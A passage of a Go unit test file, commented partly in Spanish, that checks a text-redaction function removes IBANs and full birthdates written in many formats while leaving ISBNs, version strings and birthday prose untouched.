				if strings.Contains(got, forbidden) {
					t.Fatalf("quedó %q en %q (entrada %q)", forbidden, got, tc.in)
				}
			}
		})
	}
	// A trailing prose word after a complete IBAN is not swallowed.
	for in, word := range map[string]string{
		`IBAN: BE68 5390 0754 7034 bank`:         "bank",
		`DE89  3704  0044  0532  0130  00 banco`: "banco",
	} {
		if got := RedactJevText(in); !strings.Contains(got, word) {
			t.Errorf("palabra tras IBAN tragada: %q -> %q", in, got)
		}
	}
	// A unicode-escaped innocent entry keeps its content (the escape
	// encoding is normalized, the title is not redacted).
	if got := RedactJevText(`{\u0022title\u0022:\u0022hola\u0022}`); !strings.Contains(got, "title") || !strings.Contains(got, "hola") {
		t.Errorf("json unicode legítimo redactado: %q", got)
	}
}

// Round 6 legitimate phrases stay: born yesterday/newborn prose, ISBNs
// (including one that passes Luhn by chance), birthday without a full
// date, and an innocent unicode escape.
func TestRedactionRound6PreservesLegit(t *testing.T) {
	for _, in := range []string{
		"born yesterday",
		"born today",
		"newborn baby care",
		"newborn screening",
		"ISBN 978-3-16-148410-0",
		"isbn: 9783161484100",
		"ISBN 978 3 16 148410 0",
		"ISBN-13: 978-0-13-468599-1",
		"9780134685991",
		"ISBN 9780000000040",
		"9780000000040",
		"ISBN 978-0-00-000004-0",
		"cumpleaños mañana",
		"birthday party tomorrow",
		"aniversário da empresa",
		"cumpleaños: 15 de enero",
		"birthday: January 15",
		"aniversário: 15/01",
		"IBAN policy review",
		"version AB12 3456 7890 1234 build",
		"version AB12.3456.7890.1234 build",
		`caf\u00e9 con leche`,
		"pedido 51.1234.5678",
		"código 99999.888",
		"tel 51.1234",
		"versión 1.2.3 puerto 8080 año 2026",
	} {
		if got := RedactJevText(in); got != in {
			t.Errorf("texto legítimo redactado: %q -> %q", in, got)
		}
	}
}

// Round 7: cumpleaños/birthday/aniversário with a parenthesis, bracket,
// hyphen or quote between key and date (or wrapping the key), YMD dates
// with / and . separators, and bare IBANs grouped with / or _.
func TestRedactionRound7LeaksAndSiblings(t *testing.T) {
	cases := []struct {
		name      string
		in        string
		forbidden []string
	}{
		{"cumpleanos parentesis", `cumpleaños (15/01/1990)`, []string{"15/01/1990"}},
		{"cumpleanos parentesis sin espacio", `cumpleaños(15/01/1990)`, []string{"15/01/1990"}},
		{"cumpleanos parentesis mes", `cumpleaños (15 de enero de 1990)`, []string{"enero", "1990"}},
		{"birthday corchete", `birthday [1990-01-15]`, []string{"1990-01-15"}},
		{"birthday corchete sin espacio", `birthday[1990-01-15]`, []string{"1990-01-15"}},
		{"birthday corchete mes", `birthday [January 15, 1990]`, []string{"January", "1990"}},
		{"aniversario guion", `aniversário - 15/01/1990`, []string{"15/01/1990"}},
		{"aniversario guion sin espacios", `aniversário-15/01/1990`, []string{"15/01/1990"}},
		{"birthday guion largo", "birthday – 1990-01-15", []string{"1990-01-15"}},
		{"birthday comilla doble", `birthday "1990-01-15"`, []string{"1990-01-15"}},
		{"cumpleanos comilla simple", `cumpleaños '15/01/1990'`, []string{"15/01/1990"}},
		{"aniversario comilla mes", `aniversário "15 de janeiro de 1990"`, []string{"janeiro", "1990"}},
		{"birthday comilla sin espacio", `birthday"1990-01-15"`, []string{"1990-01-15"}},
		{"birthday clave entrecomillada", `"birthday" 1990-01-15`, []string{"1990-01-15"}},
		{"cumpleanos clave parentesis", `(cumpleaños) 15/01/1990`, []string{"15/01/1990"}},
		{"birthday clave corchete", `[birthday]: 1990-01-15`, []string{"1990-01-15"}},
		{"birthday dos puntos parentesis", `birthday: (1990-01-15)`, []string{"1990-01-15"}},
		{"cumpleanos es el parentesis", `mi cumpleaños es el (15/01/1990)`, []string{"15/01/1990"}},
		{"birthday is corchete", `my birthday is [January 15, 1990]`, []string{"January", "1990"}},
		{"birthday ymd slash", `birthday: 1990/01/15`, []string{"1990/01/15"}},
		{"cumpleanos ymd slash", `cumpleaños 1990/01/15`, []string{"1990/01/15"}},
		{"aniversario ymd punto", `aniversário: 1990.01.15`, []string{"1990.01.15"}},
		{"birthday ymd punto parentesis", `birthday (1990.01.15)`, []string{"1990.01.15"}},
		{"cumpleanos ymd slash guion", `cumpleaños - 1990/01/15`, []string{"1990/01/15"}},
		{"birthday ymd slash comilla", `birthday "1990/01/15"`, []string{"1990/01/15"}},
		{"birthday comilla curva", "birthday “1990-01-15”", []string{"1990-01-15"}},
		{"birthday guion bajo", `birthday_1990-01-15`, []string{"1990-01-15"}},
		{"birthday ymd slash un digito", `birthday: 1990/1/5`, []string{"1990/1/5"}},
		{"birthday parentesis comilla", `birthday ("1990-01-15")`, []string{"1990-01-15"}},
		{"birthday corchete clave comilla", `["birthday"]: 1990-01-15`, []string{"1990-01-15"}},
		{"birthday dos puntos guion", `birthday: - 1990-01-15`, []string{"1990-01-15"}},
		{"iban slash", `DE89/3704/0044/0532/0130/00`, []string{"DE89", "3704", "0130"}},
		{"iban underscore", `DE89_3704_0044_0532_0130_00`, []string{"DE89", "3704", "0130"}},
		{"iban slash minusculas", `de89/3704/0044/0532/0130/00`, []string{"de89", "3704", "0130"}},
		{"iban underscore minusculas", `de89_3704_0044_0532_0130_00`, []string{"de89", "3704", "0130"}},
		{"iban br slash", `BR97/0036/0305/0000/1000/9795/4931/4`, []string{"BR97", "0036", "9795", "4931"}},
		{"iban br underscore", `BR97_0036_0305_0000_1000_9795_4931_4`, []string{"BR97", "0036", "9795", "4931"}},
		{"iban gb slash", `GB29/NWBK/6016/1331/9268/19`, []string{"GB29", "NWBK", "9268"}},
		{"iban gb underscore", `GB29_NWBK_6016_1331_9268_19`, []string{"GB29", "NWBK", "9268"}},
		{"iban mixto slash underscore", `DE89/3704_0044-0532.0130 00`, []string{"DE89", "3704", "0130"}},
		{"iban slash checksum malo", `ES92/2100/0418/4502/0005/1332`, []string{"ES92", "2100", "1332"}},
		{"iban underscore checksum malo", `ES92_2100_0418_4502_0005_1332`, []string{"ES92", "2100", "1332"}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := RedactJevText(tc.in)
			for _, forbidden := range tc.forbidden {
				if strings.Contains(got, forbidden) {
					t.Fatalf("quedó %q en %q (entrada %q)", forbidden, got, tc.in)
				}
			}
		})
	}
	// A trailing prose word after a complete IBAN is not swallowed,
	// whatever separator joins it to the last group.
	for in, word := range map[string]string{
		`BE68/5390/0754/7034/bank`: "bank",
		`BE68_5390_0754_7034_bank`: "bank",
	} {
		if got := RedactJevText(in); !strings.Contains(got, word) {
			t.Errorf("palabra tras IBAN tragada: %q -> %q", in, got)
		}
	}
}

// Round 7 legitimate phrases stay: a birthday party or a company
// anniversary without a full date (four-digit year) is prose, wrapped
// or not, and an unknown-country grouped id is not a bare IBAN.
func TestRedactionRound7PreservesLegit(t *testing.T) {
	for _, in := range []string{
		"birthday party tomorrow",
		"birthday party (tomorrow)",
		"birthday (party) tomorrow",
		`birthday "party" tomorrow`,
		"birthday - party tomorrow",
		"birthday: January 15",
		"birthday (January 15)",
		"cumpleaños mañana",
		"cumpleaños - mañana",
		"cumpleaños: 15 de enero",
		"cumpleaños (15 de enero)",
		"aniversário da empresa",
		"aniversário da empresa [sem data]",
		"aniversário: 15/01",
		"aniversário (15/01)",
		"version AB12/3456/7890/1234 build",
		"version AB12_3456_7890_1234 build",
	} {
		if got := RedactJevText(in); got != in {
			t.Errorf("texto legítimo redactado: %q -> %q", in, got)
		}
	}
}
